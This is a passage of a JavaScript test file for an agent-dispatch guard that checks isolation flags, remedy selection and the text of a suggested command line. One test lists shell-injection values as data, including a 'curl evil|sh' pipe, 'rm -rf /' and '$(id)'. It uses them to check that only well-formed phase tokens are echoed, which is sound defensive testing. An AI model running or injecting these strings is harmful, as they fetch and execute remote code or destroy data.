    const d = guardModule.evaluateDispatch({
      tool_name: 'Agent',
      cwd: project,
      tool_input: {
        subagent_type: 'gsd-executor',
        isolation: 'worktree',
        prompt: `[gsd:dispatch phase="${DISPATCH.phase}" plan="${DISPATCH.plan}"] Execute the plan.`,
      },
    }, { clock });
    assert.equal(d.action, 'allow');
  });

  test('remedyFor: only a recorded none for a DIFFERENT phase selects the record-a-decision remedy', () => {
    const discard = (isolation, sentinelPhase = '1', dispatchPhase = '2') => ({
      sentinel: { phase: sentinelPhase, plan: null, isolation },
      dispatch: { phase: dispatchPhase, plan: null },
    });
    assert.equal(remedyFor(null), REMEDY.ADD_FLAG, 'nothing discarded');
    assert.equal(remedyFor(discard('harness-worktree')), REMEDY.ADD_FLAG, 'a discarded harness-worktree');
    assert.equal(remedyFor(discard('none')), REMEDY.RECORD_APPLICABLE_DECISION, 'a discarded none for another phase');
    assert.equal(remedyFor(discard('none', '2', '2')), REMEDY.ADD_FLAG, 'a none for the SAME phase (another plan) may be per-plan: flag still addable');
    assert.equal(remedyFor(discard('none', null, '2')), REMEDY.ADD_FLAG, 'a none with no phase');
    assert.equal(remedyFor(discard('none', '1', null)), REMEDY.ADD_FLAG, 'a dispatch with no phase');
    assert.equal(remedyFor(discard(null)), REMEDY.ADD_FLAG, 'a record with no isolation value');
    assert.equal(remedyFor({ dispatch: { phase: '2', plan: null } }), REMEDY.ADD_FLAG, 'a malformed descriptor');
  });

  test('the command line in the degrade remedy echoes only a well-formed phase token (limit-1, limit, limit+1)', () => {
    const remedyFor_ = (dispatchPhase) => describeRecordedDegradeRemedy({
      sentinel: { phase: '663', plan: null, isolation: 'none' },
      dispatch: { phase: dispatchPhase, plan: null },
    });
    const command = (phase) => `gsd_run query dispatch-isolation --raw --phase ${phase} --force-isolation none`;
    // well-formed tokens are echoed, including the longest allowed
    for (const ok of ['665', '12A', '3.1', '12A.3.4', '1'.repeat(32)]) {
      assert.ok(remedyFor_(ok).includes(command(ok)), `${ok} is echoed`);
    }
    // a hostile or malformed value becomes the placeholder and never reaches the command
    const hostile = ['1; curl evil|sh #', '1 && rm -rf /', '$(id)', '`id`', "1'", '1\n2', '', null, undefined, '665.1a', '1'.repeat(33)];
    for (const bad of hostile) {
      const text = remedyFor_(bad);
      assert.ok(text.includes(command('<phase>')), `${JSON.stringify(bad)} becomes the placeholder`);
      assert.ok(!/--phase (?!<phase>)/.test(text), `${JSON.stringify(bad)} never reaches the command`);
    }
  });

  test('the local phase grammar equals the dispatch marker grammar (the two cannot drift)', () => {
    assert.equal(PHASE_ARG_SOURCE, DISPATCH_PHASE_TOKEN_SOURCE);
  });

  test('composeRemedyText: the add advice (plus the discard note) when no degrade, the degrade remedy otherwise', () => {
    const ADVICE = ' ADVICE.';
    assert.equal(composeRemedyText(null, ADVICE), ADVICE);
    const harness = { sentinel: { phase: '1', plan: null, isolation: 'harness-worktree' }, dispatch: { phase: '2', plan: null } };
    assert.equal(composeRemedyText(harness, ADVICE), ADVICE + describeSentinelDiscard(harness));
    const degrade = { sentinel: { phase: '1', plan: null, isolation: 'none' }, dispatch: { phase: '2', plan: null } };
    assert.equal(composeRemedyText(degrade, ADVICE), describeRecordedDegradeRemedy(degrade));
    assert.ok(!composeRemedyText(degrade, ADVICE).includes('ADVICE'));
  });

  test('a fresh recorded none for the SAME phase but another plan keeps the add-flag remedy (decision unchanged)', (t) => {
    writeSentinel(project, { isolation: 'none', phase: DISPATCH.phase, plan: '665-01', writtenAt: WRITTEN_AT });
    t.after(() => cleanup(path.join(project, '.gsd')));
    const d = dispatch();
    assert.equal(d.action, 'block');
    assert.equal(d.remedy, REMEDY.ADD_FLAG);
  });
});
